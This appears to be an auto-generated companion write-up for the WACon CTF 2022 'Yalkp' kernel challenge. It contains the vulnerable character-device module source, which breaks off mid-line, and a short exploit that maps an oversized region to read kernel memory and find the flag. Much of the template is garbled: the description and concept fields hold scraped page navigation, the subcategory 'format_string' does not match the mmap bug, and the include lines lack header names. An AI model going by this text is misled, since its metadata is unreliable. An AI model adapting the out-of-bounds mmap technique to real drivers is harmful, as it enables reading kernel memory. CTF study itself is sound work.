# WACon CTF 2022 qual - Yalkp : Kernel mmap handler exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-996B180561E604D4`
> Repository: url/uz56764-tistory-com-33d6dcc5ff
> Original path: https://uz56764.tistory.com/97
> Source: https://uz56764.tistory.com/97
> License: not stated
> Validation: unverified
> Verification: imported
> Category: pwn

**Category:** `pwn`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

PostListinCategory - END article_content 페이스북 트위터 카카오스토리 카카오톡 area_tag

## Concept

PostListinCategory - END article_content 페이스북 트위터 카카오스토리 카카오톡 area_tag

## Objective

Reproduce the documented solution for WACon CTF 2022 qual - Yalkp : Kernel mmap handler exploitation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
#include  // 리눅스 디바이스 관련 헤더파일을 포함
#include  // 파일 시스템 관련 헤더파일을 포함
#include  // 커널 관련 헤더파일을 포함
#include  // 연결 리스트 관련 헤더파일을 포함
#include  // 모듈 관련 헤더파일을 포함
#include  // 뮤텍스 관련 헤더파일을 포함
#include  // 난수 관련 헤더파일을 포함
#include  // 슬랩 할당자 관련 헤더파일을 포함
#include  // 사용자 공간 접근 관련 헤더파일을 포함
#include  // 메모리 관리 관련 헤더파일을 포함

#define DEVICE_NAME "chall" // 디바이스 이름을 "chall"로 설정
#define CLASS_NAME "chall" // 클래스 이름을 "chall"로 설정
#define NOTE_SIZE (0x1000 * 16) // 노트 크기를 설정 (16KB)

MODULE_AUTHOR("r4j"); // 모듈 작성자를 "r4j"로 설정
MODULE_LICENSE("GPL"); // 모듈 라이선스를 GPL로 설정

// 파일 연산 구조체에 대한 함수 선언
static int chall_open(struct inode *inode, struct file *file);
static int chall_release(struct inode *inode, struct file *file);
static int chall_mmap(struct file *file, struct vm_area_struct *vma);
static ssize_t chall_write(struct file *filp, const char __user *buf, size_t count, loff_t *f_pos);

// 변수 선언
static int major; // 메이저 번호를 저장하는 변수
static struct class *chall_class = NULL; // 클래스 포인터를 NULL로 초기화
static struct device *chall_device = NULL; // 디바이스 포인터를 NULL로 초기화

// 파일 연산 구조체 정의
static struct file_operations chall_fops = {
    .open = chall_open, // 열기 연산에 대한 함수 지정
    .release = chall_release, // 닫기 연산에 대한 함수 지정
    .mmap = chall_mmap, // 메모리 매핑 연산에 대한 함수 지정
    .write = chall_write, // 쓰기 연산에 대한 함수 지정
    .owner = THIS_MODULE // 모듈 소유자를 현재 모듈로 지정
};

// 커스텀 데이터 타입 정의
typedef struct chall_ctx {
    struct page * note; // 페이지 포인터를 저장하는 멤버
    unsigned long size; // 크기를 저장하는 멤버
} chall_ctx;

int chall_opens = 0; // 열린 횟수를 저장하는 정적

static vm_fault_t chall_vm_fault(struct vm_fault *vmf) { // 페이지 폴트 핸들러 정의
    struct vm_area_struct *vma = vmf->vma; // 가상 메모리 영역 구조체 포인터 추출
    chall_ctx * ctx = vma->vm_file->private_data; // 커스텀 데이터 구조체 포인터 추출
    
    unsigned long offset = vmf->address - vma->vm_start; // 주소에서 시작 주소를 빼서 오프셋 계산
    int pgoff = offset >> PAGE_SHIFT; // 오프셋을 페이지 크기로 나눠서 페이지 오프셋 계산
    int pfn = page_to_pfn(ctx->note) + pgoff; // 페이지 프레임 번호 계산

    return vmf_insert_pfn(vma, vmf->address, pfn); // 계산한 페이지 프레임 번호로 페이지 삽입
}

static const struct vm_operations_struct chall_vm_ops = { // 가상 메모리 연산 구조체 정의
    .fault = chall_vm_fault, // 페이지 폴트 핸들러 함수 지정
};

static int chall_open(struct inode *inode, struct file *file) { // 파일 열기 함수 정의
    chall_ctx * ctx;
    if(chall_opens++) // 파일이 이미 열려있으면 에러 반환
        return -ENOMEM;

    ctx = kzalloc(sizeof(chall_ctx), GFP_KERNEL); // 커널 메모리에서 커스텀 데이터 구조체 크기만큼 할당
    if(ctx == NULL) // 할당 실패하면 에러 반환
        return -ENOMEM;
    
    ctx->note = alloc_pages(GFP_KERNEL, get_order(NOTE_SIZE)); // 페이지 할당
    if(ctx->note == NULL) { // 페이지 할당 실패하면 메모리 해제 후 에러 반환
        kfree(ctx);
        return -ENOMEM;
    }

    ctx->size = NOTE_SIZE; // 페이지 크기 설정
    file->private_data = ctx; // 파일의 private_data 포인터에 커스텀 데이터 연결
    return 0; // 성공 반환
}

static int chall_release(struct inode *inode, struct file *file) { // 파일 닫기 함수 정의
    chall_ctx * ctx = file->private_data; // 파일의 private_data에서 커스텀 데이터 구조체 포인터 추출
    if(ctx) { // 유효한 포인터이면
        __free_pages(ctx->note, get_order(NOTE_SIZE)); // 페이지 해제
        kfree(ctx); // 커널 메모리에서 커스텀 데이터 구조체 해제
        file->private_data = NULL; // 파일의 private_data 포인터 초기화
    }
    return 0; // 성공 반환
}

static ssize_t chall_write(struct file *file, const char __user *buf, size_t count, loff_t *f_pos) { // 파일 쓰기 함수 정의
    chall_ctx * ctx;
    unsigned char * note_ptr;

    if (file->f_pos f_pos >= NOTE_SIZE) return 0; // 파일 위치가 유효하지 않으면 0 반환
    if (count  NOTE_SIZE) count = NOTE_SIZE - *f_pos; // 쓰려는 바이트 수가 NOTE_SIZE보다 크면 조정

    ctx = file->private_data; // 파일의 private_data에서 커스텀 데이터 구조체 포인터 추출
    note_ptr = page_to_virt(ctx->note) + *f_pos; // 페이지를 가상 주소로 변환 후 파일 위치를 더해 노트 포인터 계산
    if (copy_from_user(note_ptr, buf, count)) return -EFAULT; // 사용자 공간에서 커널 공간으로 데이터 복사. 실패하면 에러 반환

    *f_pos += count; // 파일 위치를 쓴 바이트 수만큼 이동
    return count; // 쓴 바이트 수 반환
}

static int chall_mmap(struct file *file, struct vm_area_struct *vma) { // 메모리 매핑 함수 정의
    chall_ctx * ctx = file->private_data; // 파일의 private_data에서 커스텀 데이터 구조체 포인터 추출
    unsigned int vma_size = vma->vm_end - vma->vm_start; // 가상 메모리 영역 크기 계산
    if(vma_size != ctx->size) // 요청한 메모리 영역 크기와 페이지 크기가 다르면 에러 반환
        return -EINVAL;

    if (vma->vm_flags & VM_WRITE) // 메모리 영역에 쓰기 플래그가 설정되어 있으면 에러 반환
        return -EPERM;

    vma->vm_flags &= ~VM_MAYWRITE; // 메모리 영역에서 쓰기 가능 플래그 제거
    vma->vm_file = file; // 메모리 영역의 파일 포인터 설정
    vma->vm_ops = &chall_vm_ops; // 메모리 영역의 연산 구조체 설정
    vma->vm_flags |= VM_DONTDUMP | VM_PFNMAP | VM_DONTEXPAND | VM_DONTCOPY; // 메모리 영역 플래그 설정

    remap_pfn_range(vma, vma->vm_start, page_to_pfn(ctx->note), vma_size, vma->vm_page_prot); // 페이지 프레임 번호 범위 재매핑
    return 0; // 성공 반환
}

static int __init init_chall(void) { // 모듈 초기화 함수 정의
    major = register_chrdev(0, DEVICE
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
#include 
#include 
#include 
#include 
#include 

int main(void){
    int fd = open("/dev/chall", O_RDWR);
    unsigned long int size = (0x1000 * 16) + 0xf00000000;
    char *kmem = mmap(0, size, PROT_READ, MAP_SHARED, fd, 0);
    printf("kmem : %p",kmem);

    for(unsigned long int i = 0; i < size; i = i + 0x1000){
        if(kmem[i] && (strncmp(&kmem[i], "WACon", 5)==0) ){
            printf("%s\n", &kmem[i]);
            break;
        } else {
            printf("%p\n", i);
        }
    }
}
```

## Source

- Repository: `url/uz56764-tistory-com-33d6dcc5ff`
- Path: `https://uz56764.tistory.com/97`
- Commit: ``
- URL: https://uz56764.tistory.com/97

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
